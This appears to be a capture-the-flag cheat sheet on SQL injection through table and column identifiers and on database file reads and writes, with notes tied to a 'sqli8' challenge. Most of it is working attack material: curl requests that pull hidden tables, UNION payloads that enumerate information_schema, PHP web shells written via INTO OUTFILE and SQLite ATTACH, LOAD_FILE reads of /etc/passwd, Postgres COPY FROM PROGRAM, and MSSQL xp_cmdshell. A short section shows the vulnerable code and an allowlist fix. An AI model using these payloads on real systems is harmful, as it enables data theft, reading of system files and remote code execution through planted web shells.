# SQLi file read / write & identifier injection

## Identifier injection (table/column name from the request)
**Signs**: "export a report for table X", `/report/<table>`, `?sort=<column>`, `?order=asc`. The UI
shows only some tables — "some rows are kept out". Identifiers can't be parameterised, so they're
often concatenated:
```bash
curl -s $T/report/vault                       # export a table the UI never lists
curl -s $T/reports/vault.csv | grep -o 'flag{[^}]*}'
```
Guess table names: `vault`, `secret(s)`, `flag(s)`, `users`, `admin`, `config`, `keys` or list
`information_schema.tables` through another injection. `ORDER BY` injection → boolean blind via
`ORDER BY (CASE WHEN (<cond>) THEN name ELSE price END)`.

### Steps (sqli8-style "export a report")

| Step | Do | You see | Means → next |
|---|---|---|---|
| 1 | click an export in the UI, watch F12 → Network | `GET /report/transfers` then a download from `/reports/transfers.csv` | the **table name** is in the URL and the result is a **file** → step 2 |
| 2 | `curl -s $T/report/vault` | "report ready" / redirect / 200 (not "unknown table") | the app accepted a table it never lists |
| 3 | `curl -s $T/reports/vault.csv` | CSV rows of the hidden table | `grep flag{` → done |
| 3b | 404 on the CSV | | try other names (`secrets`, `flags`, `keys`…), `.txt`/no extension, check the exact download URL from step 1 |
| 3c | "file already exists" / 500 on the 2nd try | | `INTO OUTFILE` won't overwrite: just download the file that's already there |
| 4 | name not guessable? | | inject in the identifier to list tables: `/report/transfers UNION SELECT table_name,2,3 FROM information_schema.tables-- -` (match the column count) then download that report |

### Why sqlmap usually fails here
- sqlmap's payloads assume a **value** in a condition (`id = 1 AND 1=1`). After a table name that
  becomes `SELECT * FROM transfers AND 1=1` → syntax error, so its true/false tests never work.
- The result lands in a **file on another URL**, not in the page; sqlmap never looks there.
- Try it anyway (`sqlmap -u "$T/report/transfers*" --batch --level 3`) — if "not injectable", do the
  steps above (2 requests).

### Why it happens / fix
Identifiers (table/column names, `ASC/DESC`) **can't be bound as `?` parameters**, so developers
concatenate them:
```python
# vulnerable
table = request.view_args["table"]
db.execute(f"SELECT * FROM {table} INTO OUTFILE '/data/public/reports/{table}.csv'")
# fixed: map user input to a fixed allowlist, never pass it through
REPORTS = {"transfers": "transfers", "accounts": "accounts"}
table = REPORTS.get(request.view_args["table"])
if table is None: abort(404)
```
Also: the DB user shouldn't have `FILE` privilege, `secure_file_priv` should point to a private
dir, and exports should be served only after an authorization check.

## MySQL/MariaDB with FILE privilege
```sql
-- write (secure_file_priv must allow the dir; file must not exist)
SELECT * FROM vault INTO OUTFILE '/data/public/reports/x.csv'
' UNION SELECT '<?php system($_GET[c]); ?>',2,3 INTO OUTFILE '/var/www/html/s.php'-- -
-- read
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -
```
Check: `SELECT @@secure_file_priv`, `SELECT file_priv FROM mysql.user WHERE user=current_user()`.
Write into a folder the web app **serves** (reports/exports/uploads/static) then download it.

## Other DBMS
- Postgres: `COPY (SELECT secret FROM vault) TO '/tmp/x'`; read `pg_read_file('/etc/passwd')`;
  RCE `COPY t FROM PROGRAM 'id'` (superuser).
- SQLite: `ATTACH DATABASE '/var/www/html/s.php' AS s; CREATE TABLE s.p (x TEXT); INSERT INTO s.p VALUES ('<?php system($_GET[c]); ?>');` (needs stacked queries).
- MSSQL: `xp_cmdshell` (sysadmin): `'; EXEC xp_cmdshell 'type C:\flag.txt'--`.

Seen in: `sqli8` (TransferOps: `/report/<table>` → `SELECT * FROM <table> ... INTO OUTFILE
'/data/public/reports/<table>.csv'`, served at `/reports/<file>`).
